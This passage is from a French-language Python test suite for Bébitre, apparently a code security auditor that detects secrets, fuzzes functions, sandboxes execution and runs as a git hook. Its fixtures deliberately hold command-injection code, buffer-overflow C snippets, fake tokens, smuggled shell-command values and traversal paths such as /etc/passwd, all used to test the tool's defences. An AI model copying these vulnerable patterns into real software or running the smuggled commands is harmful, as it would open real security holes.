                os.symlink(os.path.join(d, "nulle", "part.bfd"), os.path.join(d, "lien_casse.bfd"))
            except (OSError, NotImplementedError, AttributeError):
                raise Saute("impossible de créer un lien symbolique ici (droits Windows ?)")
            res = audit(d, (1, 2))
        return (res.fiable and res.fichiers_sautes >= 1
                and any("os.system" in x for x in categories(res)))

    def balayage_fragile(cfg):   # l'ancien comportement : ça plante sur le lien
        raise OSError("[WinError 1920] Le fichier n'est pas accessible par le système")

    contre_epreuve("fichier illisible sauté et compté", ok,
                   lambda: casse(balayage, "balayer", balayage_fragile))


def test_dossier_vide_pas_de_faux_calme():
    def ok():
        with dossier({}) as d:
            res = audit(d, (1, 2))
            code = subprocess.run([sys.executable, "-m", "bebitre", d, "--etapes", "1,2",
                                   "--silencieux"], cwd=str(RACINE), capture_output=True).returncode
        phrase, feu_vert = rapport.verdict(res.trouvailles)
        return res.zero_lu and not res.fiable and not feu_vert and code == 3

    contre_epreuve("dossier vide → non fiable, code de sortie 3", ok,
                   lambda: casse(core.ResultatAudit, "fiable", property(lambda self: True)))


def test_code_non_analyse_pas_de_feu_vert():
    def ok():
        # Zig n'est pas (encore) dans la liste des langages lus.
        with dossier({"noyau.zig": "pub fn main() void {}\n", "lisezmoi.md": "bonjour\n"}) as d:
            res = audit(d, (1, 2))
        phrase, feu_vert = rapport.verdict(res.trouvailles)
        return (not feu_vert) and "🎉" not in phrase and ".zig" in phrase

    contre_epreuve("code non analysé → pas de 🎉", ok,
                   lambda: casse(e2, "EXT_CODE", set()))


def test_feu_vert_quand_merite():
    """À l'inverse : un projet Python propre, tout lu, a droit à son 🎉."""
    with dossier({"a.py": "def f(x):\n    return x + 1\n"}) as d:
        res = audit(d, (1, 2))
    phrase, feu_vert = rapport.verdict(res.trouvailles)
    assert feu_vert and "🎉" in phrase, f"feu vert refusé à tort : {phrase}"


def test_temps_max_donne_un_resultat_partiel():
    fichiers = {f"m{i}.py": 'mot_de_passe = "Sup3rM0tDeP4sse!"\n' for i in range(60)}

    def ok():
        with dossier(fichiers) as d:
            res = audit(d, (1,), budget_etape=0.000001)
        phrase, feu_vert = rapport.verdict(res.trouvailles)
        return res.partiel and not feu_vert and "PARTIEL" in phrase

    contre_epreuve("temps maximum → résultat partiel", ok,
                   lambda: casse(ConfigBebitre, "temps_ecoule", lambda self: False))


def test_exclure_un_dossier():
    fichiers = {"src/a.py": 'mot_de_passe = "Sup3rM0tDeP4sse!"\n',
                "externe/b.py": 'mot_de_passe = "Sup3rM0tDeP4sse!"\n',
                "src/externe/c.py": 'mot_de_passe = "Sup3rM0tDeP4sse!"\n'}

    def ok():
        with dossier(fichiers) as d:
            res = audit(d, (1,), exclure=("externe",))
        vus = sorted(t.fichier.replace("\\", "/") for t in res.trouvailles if t.gravite != "INFO")
        return vus == ["src/a.py"]

    contre_epreuve("--exclure", ok,
                   lambda: casse(ConfigBebitre, "est_exclu", lambda self, rel: False))


def test_arret_en_cours_garde_ce_qui_est_trouve():
    fichiers = {f"m{i:02d}.py": 'mot_de_passe = "Sup3rM0tDeP4sse!"\n' for i in range(30)}

    def ok():
        vus = {"n": 0}

        def progression(message):
            if message.startswith("secrets :"):
                vus["n"] += 1
                if vus["n"] == 11:          # on « coupe » au 11e fichier
                    raise KeyboardInterrupt()

        with dossier(fichiers) as d:
            res = audit(d, (1, 2), sur_fichier=progression)
        gardees = [t for t in res.trouvailles if "secret en dur" in t.categorie]
        return res.arrete and res.partiel and len(gardees) == 10

    contre_epreuve("arrêt en plein milieu → trouvailles gardées", ok,
                   lambda: casse(ConfigBebitre, "tampon", lambda self: []))


# ─────────────────────────── ÉTAPE 3 : ATTAQUES ──────────────────────────
BUGS = '''def dixieme_caractere(texte):
    return texte[9]

def diviser(a, b):
    return a / b

def attendre_zero(n):
    while n != 0:
        n -= 2
    return "fini"

def solide(texte):
    if not isinstance(texte, str) or len(texte) > 100:
        raise ValueError("entrée refusée")
    return texte.upper()
'''


def _fuzz(d, **kw):
    reglages = dict(timeout_attaque=2.0, nb_essais_par_fonction=25, secondes_acharnement=1.0,
                    budget_par_fichier=30.0, tests_resistance=False)
    reglages.update(kw)
    return audit(d, (3,), **reglages)


@contextlib.contextmanager
def travailleur_casse():
    """Remplace le travailleur de fuzzing par un script qui ne fait rien."""
    with tempfile.TemporaryDirectory() as t:
        faux = Path(t) / "faux_travailleur.py"
        faux.write_text("import sys\nsys.exit(0)\n", encoding="utf-8")
        with casse(e3, "_WORKER", faux):
            yield


def test_fuzzing_trouve_les_plantages():
    def trouve():
        with dossier({"bugs.py": BUGS}) as d:
            c = categories(_fuzz(d))
        return (any("Plante : dixieme_caractere()" in x for x in c)
                and any("Plante : diviser()" in x for x in c))

    def propre():   # une fonction qui refuse proprement n'est PAS signalée
        with dossier({"bugs.py": BUGS}) as d:
            return not any("solide()" in x for x in categories(_fuzz(d)))

    contre_epreuve("fuzzing : plantages", trouve, travailleur_casse, propre)


def test_gel_avec_alarme():
    def trouve():
        with dossier({"bugs.py": BUGS}) as d:
            return any("Gel / jam : attendre_zero()" in x for x in categories(_fuzz(d)))

    contre_epreuve("gel (chemin avec alarme)", trouve, travailleur_casse)


def test_gel_sans_alarme_comme_windows():
    def trouve():
        ancien = os.environ.get("BEBITRE_SANS_ALARME")
        os.environ["BEBITRE_SANS_ALARME"] = "1"
        try:
            with dossier({"bugs.py": BUGS}) as d:
                res = _fuzz(d, timeout_attaque=1.0, budget_par_fichier=6.0)
        finally:
            if ancien is None:
                os.environ.pop("BEBITRE_SANS_ALARME", None)
            else:
                os.environ["BEBITRE_SANS_ALARME"] = ancien
        dit_la_verite = any("alarme par appel : non" in (t.preuve or "") for t in res.trouvailles)
        return dit_la_verite and any("Gel / jam : attendre_zero()" in x for x in categories(res))

    contre_epreuve("gel sans alarme (chemin Windows)", trouve, travailleur_casse)


# ─────────────────────────── LE BAC À SABLE ──────────────────────────────
SCRIPT_GARDE = r'''
import os, sys
sys.path.insert(0, sys.argv[1])
mode, bac, dehors = sys.argv[2], sys.argv[3], sys.argv[4]
if mode == "avec":
    import _garde_fous
    _garde_fous.installer([bac], lambda *a: None)
canari = os.path.join(dehors, "canari.txt")
actions = [
    lambda: os.system('"%s" -c "open(r\'%s\', \'w\').close()"' % (sys.executable, canari + ".commande")),
    lambda: open(canari + ".ecriture", "w").close(),
    lambda: os.remove(os.path.join(dehors, "victime.txt")),
]
for action in actions:
    try:
        action()
    except Exception:
        pass
'''


def test_garde_fous_du_bac_a_sable():
    """Les canaris : hors du bac, rien ne doit apparaître ni disparaître.
    Sabotage = le même code SANS garde-fous : là, les canaris doivent trahir la
    fuite (sinon l'essai ne verrait pas une vraie fuite)."""
    def jouer(mode):
        with tempfile.TemporaryDirectory() as base:
            bac, dehors = os.path.join(base, "bac"), os.path.join(base, "dehors")
            os.mkdir(bac)
            os.mkdir(dehors)
            Path(dehors, "victime.txt").write_text("ne pas effacer", encoding="utf-8")
            script = Path(base) / "jouer.py"
            script.write_text(SCRIPT_GARDE, encoding="utf-8")
            subprocess.run([sys.executable, "-I", str(script), str(RACINE / "bebitre"),
                            mode, bac, dehors], cwd=bac, capture_output=True, timeout=60)
            return sorted(os.listdir(dehors))

    assert jouer("avec") == ["victime.txt"], f"le bac à sable a fui : {jouer('avec')}"
    sans = jouer("sans")
    assert sans != ["victime.txt"], (
        "sans garde-fous, les canaris n'ont rien vu → l'essai ne détecterait pas une fuite")


def test_injection_prouvee_par_le_temoin():
    code = "import os\ndef lancer(entree):\n    return os.system('echo ' + entree)\n"

    def trouve():
        with dossier({"a.py": code}) as d:
            res = _fuzz(d)
        preuves = [t for t in res.trouvailles if "Injection de commande PROUVÉE : lancer()" in t.categorie]
        return bool(preuves) and preuves[0].ligne == 3

    def propre():   # commande fixe : notée, mais PAS « prouvée » comme injection
        fixe = "import os\ndef lancer(entree):\n    return os.system('echo bonjour')\n"
        with dossier({"a.py": fixe}) as d:
            return not any("PROUVÉE" in x for x in categories(_fuzz(d)))

    contre_epreuve("injection prouvée par le témoin", trouve, travailleur_casse, propre)


# ───────────────────────── LA CARTE DU PROJET (point 6) ──────────────────────
def _avec_carte(fichiers: dict, carte: str) -> dict:
    return dict(fichiers, **{".bebitre/carte.md": carte})


PROJET_CARTE = {
    "src/coeur.py": "import os\ndef f(x):\n    os.system('echo ' + x)\n",
    "ailleurs/dangereux.py": "import os\ndef g(x):\n    os.system('echo ' + x)\n",
    "ailleurs/cle.py": f"JETON = '{FAUX_GITHUB}'\n",
    "essais/essai.py": "import os\ndef h(x):\n    os.system('echo ' + x)\n",
}
CARTE = ("# Carte\n\ndate: 2099-01-01\n\n## À nous\n- src/\n\n## Venus d'ailleurs (à ne pas fouiller)\n- ailleurs/\n\n"
         "## Essais (gravité abaissée)\n- essais/\n")


def test_carte_ne_cache_jamais_un_critique():
    """Contre-épreuve de la mission : un secret planté dans un dossier que la carte
    dit de sauter doit QUAND MÊME sortir. Et le dossier sauté est écrit en haut."""
    def ok():
        with dossier(_avec_carte(PROJET_CARTE, CARTE)) as d:
            res = audit(d, (1, 2))
            md = rapport.construire_markdown(res.cfg, res.trouvailles)
        vus = {(t.fichier.replace("\\", "/"), t.gravite) for t in res.trouvailles if t.gravite != "INFO"}
        secret_sorti = ("ailleurs/cle.py", "CRITIQUE") in vus
        reste_saute = not any(f == "ailleurs/dangereux.py" for f, _g in vus)
        en_haut = 0 < md.find("NON fouillés à cause de la carte") < md.find("## Ce que l'araignée")
        return secret_sorti and reste_saute and en_haut and "`ailleurs/`" in md

    contre_epreuve("carte : ne cache jamais un CRITIQUE", ok,
                   lambda: casse(e1, "GRAVITE_CRITIQUE", "(personne)"))


def test_carte_gravite_essais_et_portes():
    carte = CARTE + "\n## Portes d'entrée\n- src/coeur.py — reçoit des données\n"

    def ok():
        fichiers = dict(PROJET_CARTE, **{"essais/cle.py": f"JETON = '{FAUX_GITHUB}'\n"})
        with dossier(_avec_carte(fichiers, carte)) as d:
            res = audit(d, (1, 2))
        g = {t.fichier.replace("\\", "/"): t.gravite for t in res.trouvailles
             if t.etape in ("secrets", "defenses") and t.fichier}
        return (g.get("essais/essai.py") == "MOYENNE"       # HAUTE abaissée d'un cran
                and g.get("essais/cle.py") == "CRITIQUE"    # un CRITIQUE n'est jamais abaissé
                and g.get("src/coeur.py") == "HAUTE")       # déjà au plafond : pas de « CRITIQUE » inventé

    contre_epreuve("carte : essais abaissés, CRITIQUE intact", ok,
                   lambda: casse(carte_projet, "_PLUS_BAS", {"HAUTE": "INFO", "MOYENNE": "INFO",
                                                             "BASSE": "INFO", "CRITIQUE": "INFO"}))
    # Une porte d'entrée relève un indice d'un cran.
    with dossier(_avec_carte({"src/lit.c": "void f(char *a, char *b, int n) {\n    memcpy(a, b, n);\n}\n"},
                             "# Carte\ndate: 2099-01-01\n## Portes d'entrée\n- src/lit.c\n")) as d:
        res = audit(d, (2,))
    assert [t.gravite for t in res.trouvailles if t.fichier] == ["MOYENNE"], "la porte d'entrée n'a pas relevé la gravité"


def test_carte_est_une_donnee():
    """La carte est lue comme du texte. Rien de ce qui s'y trouve n'est exécuté, et
    un chemin qui sort du projet est refusé (et le rapport le dit)."""
    def ok():
        with tempfile.TemporaryDirectory() as dehors:
            canari = os.path.join(dehors, "canari.txt")
            carte = ("# Carte\ndate: 2099-01-01\n## Venus d'ailleurs\n"
                     f"- $(python -c \"open(r'{canari}','w')\")\n- `touch {canari}`\n"
                     "- ../../etc\n- /etc/passwd\n- C:\\Windows\n- ~/secrets\n- ailleurs/\n"
                     "## Notes\n- __import__('os').system('echo pirate')\n")
            with dossier(_avec_carte(PROJET_CARTE, carte)) as d:
                res = audit(d, (1, 2))
            c = next(t for t in res.trouvailles if t.etape == "carte").extra
            return (not os.path.exists(canari) and c["ailleurs"].count("ailleurs") == 1
                    and len(c["refuses"]) >= 4 and res.fiable)

    contre_epreuve("carte : une donnée, jamais exécutée", ok,
                   lambda: casse(carte_projet, "_chemin_propre", lambda brut: brut.strip() or None))


def test_carte_a_rafraichir():
    def ok():
        with dossier(_avec_carte(PROJET_CARTE, CARTE.replace("2099-01-01", "2000-01-01"))) as d:
            res = audit(d, (1,))
            md = rapport.construire_markdown(res.cfg, res.trouvailles)
        with dossier(_avec_carte(PROJET_CARTE, CARTE)) as d:      # carte datée du futur : à jour
            md_a_jour = rapport.construire_markdown(*(lambda r: (r.cfg, r.trouvailles))(audit(d, (1,))))
        return "Carte à rafraîchir" in md and "Carte à rafraîchir" not in md_a_jour

    contre_epreuve("carte : périmée → « à rafraîchir »", ok,
                   lambda: casse(carte_projet, "fichiers_changes_depuis", lambda *a: (0, [])))


def test_carte_faille_reparee_de_retour():
    carte = "# Carte\ndate: 2099-01-01\n## Failles déjà réparées\n- a.c:3 — strcpy sans borne\n"
    casse_encore = "void f(const char *e) {\n    char t[16];\n    strcpy(t, e);\n}\n"
    repare = "void f(const char *e) {\n    char t[16];\n    snprintf(t, sizeof t, \"%s\", e);\n}\n"

    def ok():
        with dossier(_avec_carte({"a.c": casse_encore}, carte)) as d:
            revenue = [(t.categorie, t.gravite) for t in audit(d, (2,)).trouvailles if t.fichier]
        with dossier(_avec_carte({"a.c": repare}, carte)) as d:
            c = next(t for t in audit(d, (2,)).trouvailles if t.etape == "carte").extra
        return (len(revenue) == 1 and revenue[0][0].startswith("⚠️ Faille réparée de retour ?")
                and revenue[0][1] == "HAUTE" and "rien ne sonne" in c["reparees"][0][2])

    contre_epreuve("carte : faille réparée de retour", ok, lambda: casse(carte_projet, "_TITRES", ()))


def test_sans_carte_comme_avant():
    """Sans carte (ou avec --sans-carte), Bébitre marche comme avant."""
    with dossier(PROJET_CARTE) as d:
        sans = audit(d, (1, 2))
    with dossier(_avec_carte(PROJET_CARTE, CARTE)) as d:
        ignoree = audit(d, (1, 2), sans_carte=True)
    cle = lambda r: sorted((t.fichier, t.categorie, t.gravite) for t in r.trouvailles if t.fichier)  # noqa: E731
    assert not any(t.etape == "carte" for t in sans.trouvailles), "une carte fantôme a été suivie"
    assert cle(sans) == cle(ignoree), "--sans-carte ne donne pas le même résultat que pas de carte"
    assert any(f == os.path.join("ailleurs", "dangereux.py") or f == "ailleurs/dangereux.py"
               for f, _c, _g in cle(sans)), "sans carte, ailleurs/ aurait dû être fouillé"


def test_commande_carte_ecrit_un_modele():
    with dossier(dict(PROJET_CARTE, **{"README.md": "# Mon noyau\n\nUn noyau écrit à partir de zéro.\n"})) as d:
        with contextlib.redirect_stdout(open(os.devnull, "w", encoding="utf-8")):
            assert veille.ecrire_carte(d) == 0
            cible = Path(d) / ".bebitre" / "carte.md"
            texte = cible.read_text(encoding="utf-8")
            cible.write_text(texte + "\n- marque\n", encoding="utf-8")
            assert veille.ecrire_carte(d) == 2, "le modèle a écrasé une carte existante"
        assert cible.read_text(encoding="utf-8").endswith("- marque\n")
        assert "Mon noyau" in texte and "Un noyau écrit à partir de zéro." in texte
        assert all(nom in texte for nom in ("src/", "ailleurs/", "essais/")), "les dossiers trouvés ne sont pas listés"
        assert carte_projet.lire(texte, cible).vide(), "le modèle vide change déjà quelque chose"


# ─────────────────────── ELLE VEILLE : le crochet (point 4) ──────────────────
@contextlib.contextmanager
def depot(fichiers: dict):
    """Un vrai dépôt Git jetable, avec un premier enregistrement."""
    if not shutil.which("git"):
        raise Saute("git n'est pas installé sur cette machine")
    with dossier(fichiers) as d:
        d = os.path.realpath(d)
        for args in (["init", "-q"], ["config", "user.email", "essai@exemple.test"],
                     ["config", "user.name", "essai"], ["config", "commit.gpgsign", "false"],
                     ["config", "core.autocrlf", "false"], ["add", "-A"],
                     ["commit", "-q", "--no-verify", "-m", "départ"]):
            subprocess.run(["git", "-C", d, *args], check=True, capture_output=True)
        yield d


def _git(d, *args):
    return subprocess.run(["git", "-C", d, *args], capture_output=True, text=True,
                          encoding="utf-8", errors="replace")


def _muet(fonction, *args, **kw):
    """Appelle une commande de la veille sans son bavardage."""
    with open(os.devnull, "w", encoding="utf-8") as nul, \
            contextlib.redirect_stdout(nul), contextlib.redirect_stderr(nul):
        return fonction(*args, **kw)


def _ecrire(d, rel, contenu, ajouter=True):
    Path(d, rel).parent.mkdir(parents=True, exist_ok=True)
    Path(d, rel).write_text(contenu, encoding="utf-8")
    if ajouter:
        subprocess.run(["git", "-C", d, "add", "--", rel], check=True, capture_output=True)


def _journal(d) -> list:
    try:
        return [l for l in Path(d, ".bebitre", "journal.md").read_text(encoding="utf-8").splitlines()
                if l.startswith("- ")]
    except OSError:
        return []


def test_veille_voit_un_secret_dans_un_fichier_modifie():
    def ok():
        with depot({"a.py": "x = 1\n"}) as d:
            _muet(veille.installer, d, sans_base=True)
            _ecrire(d, "a.py", f"x = 1\nJETON = '{FAUX_GITHUB}'\n")
            avertit = _muet(veille.veiller, d)              # mode avertir : dit, ne bloque pas
            ligne = (_journal(d) or [""])[-1]
            _muet(veille.changer_mode, d, "bloquer")
            bloque = _muet(veille.veiller, d)               # mode bloquer : arrête
            return avertit == 0 and bloque == 1 and "[CRITIQUE] Jeton GitHub — a.py:2" in ligne

    contre_epreuve("veille : secret dans un fichier modifié", ok,
                   lambda: casse(veille, "_fichiers_de_l_enregistrement", lambda racine: []))


def test_veille_ne_relit_pas_un_fichier_non_touche():
    def ok():
        with depot({"vieux.py": "import os\ndef f(x):\n    os.system('echo ' + x)\n", "b.py": "y = 1\n"}) as d:
            _muet(veille.installer, d, sans_base=True)
            _ecrire(d, "b.py", "y = 2\n")
            _muet(veille.veiller, d)
            ligne = (_journal(d) or [""])[-1]
            return "1 fichier(s) : b.py" in ligne and "nouveau : 0" in ligne and "vieux.py" not in ligne

    def tout_relire(racine):
        return [n for n in _git(str(racine), "ls-files").stdout.split("\n") if n]

    contre_epreuve("veille : un fichier non touché n'est pas relu", ok,
                   lambda: casse(veille, "_fichiers_de_l_enregistrement", tout_relire))


def test_veille_une_alerte_connue_ne_revient_pas():
    def ok():
        with depot({"a.py": "x = 1\n"}) as d:
            _muet(veille.installer, d, sans_base=True)
            _ecrire(d, "a.py", "import os\ndef f(x):\n    os.system('echo ' + x)\n")
            _muet(veille.veiller, d)
            _ecrire(d, "a.py", "# une ligne de plus : le défaut change de ligne\nimport os\ndef f(x):\n    os.system('echo ' + x)\n")
            _muet(veille.veiller, d)
            j = _journal(d)
            return len(j) == 2 and "nouveau : 1" in j[0] and "nouveau : 0" in j[1] and "déjà connu : 1" in j[1]

    contre_epreuve("veille : une alerte déjà connue ne revient pas", ok,
                   lambda: casse(veille, "empreinte", lambda t, ligne="": os.urandom(6).hex()))


def test_veille_n_ecrase_pas_un_crochet_existant():
    le_mien = "#!/bin/sh\n# mon crochet à moi\nexit 0\n"

    def ok():
        with depot({"a.py": "x = 1\n"}) as d:
            crochet = veille.dossier_crochets(Path(d)) / "pre-commit"
            crochet.parent.mkdir(parents=True, exist_ok=True)
            crochet.write_text(le_mien, encoding="utf-8")
            code = _muet(veille.installer, d, sans_base=True)
            return (code == 2 and crochet.read_text(encoding="utf-8") == le_mien
                    and not Path(d, ".bebitre", "veille.json").exists())

    contre_epreuve("veille : un crochet existant n'est pas écrasé", ok,
                   lambda: casse(veille, "MARQUE", ""))


def test_veille_off_remet_le_projet_comme_avant():
    def photo(d):
        fichiers = sorted(str(p.relative_to(d)).replace("\\", "/") for p in Path(d).rglob("*")
                          if ".git" not in p.relative_to(d).parts[:1])
        contenus = {f: Path(d, f).read_bytes() for f in fichiers if Path(d, f).is_file()}
        crochets = sorted(p.name for p in veille.dossier_crochets(Path(d)).glob("*") if not p.name.endswith(".sample"))
        return fichiers, contenus, crochets, _git(d, "status", "--porcelain").stdout

    def ok():
        for depart in ({"a.py": "x = 1\n"},                                      # pas de .gitignore
                       {"a.py": "x = 1\n", ".gitignore": "*.o\nbuild/\n"},       # un .gitignore à garder intact
                       {"a.py": "x = 1\n", ".gitignore": b"*.o\r\nbuild/\r\n"},  # fins de ligne Windows
                       {"a.py": "x = 1\n", ".gitignore": b"*.o\n\n\n"},         # lignes vides à la fin
                       {"a.py": "x = 1\n", ".gitignore": b"*.o"}):               # pas de fin de ligne
            for discret in (False, True):
                with depot(depart) as d:
                    avant = photo(d)
                    _muet(veille.installer, d, discret=discret)
                    assert photo(d) != avant, "l'installation n'a rien changé ?"
                    if discret:
                        assert _git(d, "status", "--porcelain").stdout == avant[3], \
                            "le mode discret a laissé une trace visible par Git"
                    _ecrire(d, "a.py", "x = 2\n")
                    _muet(veille.veiller, d)
                    _git(d, "restore", "--staged", "--worktree", "a.py")
                    _muet(veille.desinstaller, d)
                    if photo(d) != avant:
                        return False
        return True

    contre_epreuve("veille : -off remet le projet comme avant", ok,
                   lambda: casse(veille, "_retirer_ignore", lambda info: None))


def test_veille_journal_sans_secret():
    def ok():
        with depot({"a.py": "x = 1\n"}) as d:
            _muet(veille.installer, d, sans_base=True)
            _ecrire(d, "a.py", f"JETON = '{FAUX_GITHUB}'\nmot_de_passe = 'Sup3rM0tDeP4sse!'\n")
            _muet(veille.veiller, d)
            ecrit = "".join(p.read_text(encoding="utf-8", errors="replace")
                            for p in Path(d, ".bebitre").glob("*") if p.is_file())
            return bool(_journal(d)) and FAUX_GITHUB not in ecrit and "Sup3rM0tDeP4sse" not in ecrit

    contre_epreuve("veille : jamais un secret dans le journal", ok,
                   lambda: casse(veille, "_court", lambda t: f"{t.categorie} {FAUX_GITHUB}"))


def test_veille_vrai_enregistrement_git():
    """De bout en bout, avec un vrai « git commit » qui lance le vrai crochet."""
    def ok():
        with depot({"a.py": "x = 1\n"}) as d:
            _muet(veille.installer, d, sans_base=True)
            _ecrire(d, "a.py", f"JETON = '{FAUX_GITHUB}'\n")
            passe = _git(d, "commit", "-q", "-m", "avec un secret, mode avertir")
            _muet(veille.changer_mode, d, "bloquer")
            _ecrire(d, "b.py", f"AUTRE = '{FAUX_STRIPE}'\n")
            arrete = _git(d, "commit", "-q", "-m", "avec un secret, mode bloquer")
            enregistres = _git(d, "log", "--format=%s").stdout
            return (passe.returncode == 0 and arrete.returncode != 0
                    and "mode bloquer" not in enregistres and len(_journal(d)) == 2)

    contre_epreuve("veille : vrai git commit", ok,
                   lambda: casse(veille, "_texte_crochet", lambda: "#!/bin/sh\n# BEBITRE-VEILLE\nexit 0\n"))


def test_veille_un_probleme_ne_bloque_jamais():
    """Si Bébitre plante, l'enregistrement passe quand même (même en mode bloquer)."""
    with depot({"a.py": "x = 1\n"}) as d:
        _muet(veille.installer, d, mode="bloquer", sans_base=True)
        _ecrire(d, "a.py", "x = 2\n")

        def plante(dossier):
            raise RuntimeError("panne simulée")

        with casse(veille, "_veiller", plante):
            assert _muet(veille.veiller, d) == 0, "une panne de Bébitre a bloqué l'enregistrement"
        assert any("problème" in l for l in _journal(d)), "la panne n'est pas notée au journal"


def test_veille_jamais_d_attaque():
    """La veille ne fait que LIRE : le code enregistré n'est jamais exécuté."""
    with tempfile.TemporaryDirectory() as dehors:
        canari = os.path.join(dehors, "execute.txt")
        with depot({"a.py": "x = 1\n"}) as d:
            _muet(veille.installer, d, sans_base=True)
            _ecrire(d, "piege.py", f"open(r'{canari}', 'w').close()\ndef f(x):\n    return x[9]\n")
            _muet(veille.veiller, d)
            assert _journal(d), "la veille n'a pas tourné"
        assert not os.path.exists(canari), "la veille a EXÉCUTÉ le code du projet"


# ─────────────────────── LE README DIT LA VÉRITÉ (point 3) ───────────────────
def test_sarif_fait_maison_sans_secret():
    import json as _json
    fichiers = {"config.py": f"JETON = '{FAUX_GITHUB}'\n",
                "a.c": "#include <string.h>\nvoid f(const char *s, size_t n)\n{\n    char t[8];\n    memcpy(t, s, n);\n}\n"}

    def ok():
        with dossier(fichiers) as d:
            res = audit(d, (1, 2), sarif=True)
            texte = rapport.construire_sarif(res.cfg, res.trouvailles)
            chemins = rapport.ecrire_rapports(res.cfg, res.trouvailles)
            ecrit = chemins["sarif"].read_text(encoding="utf-8") if "sarif" in chemins else ""
        sarif = _json.loads(texte)
        resultats = sarif["runs"][0]["results"]
        reelles = [t for t in res.trouvailles if t.gravite != "INFO" and t.etape not in rapport.ETAPES_CONTEXTE]
        c = next((r for r in resultats if r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] == "a.c"), None)
        secret = next((r for r in resultats if "config.py" in _json.dumps(r)), None)
        return (sarif["version"] == "2.1.0" and len(resultats) == len(reelles) >= 2
                and FAUX_GITHUB not in texte and FAUX_GITHUB not in ecrit and ecrit        # jamais un secret en clair
                and c is not None and c["level"] == "note"
                and c["locations"][0]["physicalLocation"]["region"]["startLine"] == 5
                and secret is not None and secret["level"] == "error"
                and all(r["ruleId"] in {x["id"] for x in sarif["runs"][0]["tool"]["driver"]["rules"]} for r in resultats)
                and all(r["partialFingerprints"]["bebitre/v1"] for r in resultats))

    def sans_option():
        with dossier(fichiers) as d:
            res = audit(d, (1, 2))
            return "sarif" not in rapport.ecrire_rapports(res.cfg, res.trouvailles)

    contre_epreuve("SARIF écrit par Bébitre, sans secret en clair", ok,
                   lambda: casse(rapport, "NIVEAU_SARIF", {}), sans_option)


def test_readme_liste_exacte_des_langages():
    """Le README donne la liste exacte des langages lus, avec leur profondeur,
    et n'écrit jamais « tous les langages »."""
    readme = (RACINE / "README.md").read_text(encoding="utf-8")
    assert "tous les langages" not in readme.lower(), "le README promet « tous les langages »"
    for langage, _fichiers, profondeur in lecture_motifs.tableau_langages():
        ligne = next((l for l in readme.splitlines() if l.startswith("|") and f"**{langage}**" in l), None)
        assert ligne, f"le README ne liste pas le langage « {langage} »"
        assert profondeur in ligne, f"README : « {langage} » devrait être marqué « {profondeur} »"
    listes = [l for l in readme.splitlines() if l.startswith("| **")]
    connus = {l for l, _f, _p in lecture_motifs.tableau_langages()}
    en_trop = [l for l in listes if ("par motifs" in l or "en profondeur" in l)
               and not any(f"**{c}**" in l for c in connus)]
    assert not en_trop, f"le README annonce un langage que Bébitre ne lit pas : {en_trop}"


# ─────────────────────────────── LANCEUR ─────────────────────────────────
def main() -> int:
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except (AttributeError, ValueError):
        pass
    essais = [(n, f) for n, f in sorted(globals().items())
              if n.startswith("test_") and callable(f)]
    reussis, rates, sautes = 0, [], []
    for nom, f in essais:
        try:
            f()
            reussis += 1
            print(f"  ✅ {nom}")
        except Saute as e:
            sautes.append(nom)
            print(f"  ⏭  {nom} — SAUTÉ : {e}")
        except AssertionError as e:
            rates.append(nom)
            print(f"  ❌ {nom} — {e}")
        except Exception as e:  # une erreur inattendue est un échec, pas un ✅
            rates.append(nom)
            print(f"  ❌ {nom} — erreur inattendue : {type(e).__name__}: {e}")
    print()
    print(f"{reussis} réussi(s), {len(rates)} raté(s), {len(sautes)} sauté(s) sur {len(essais)}")
    if sautes:
        print("Les essais sautés ne comptent PAS comme réussis.")
    return 1 if rates else 0


if __name__ == "__main__":
    sys.exit(main())
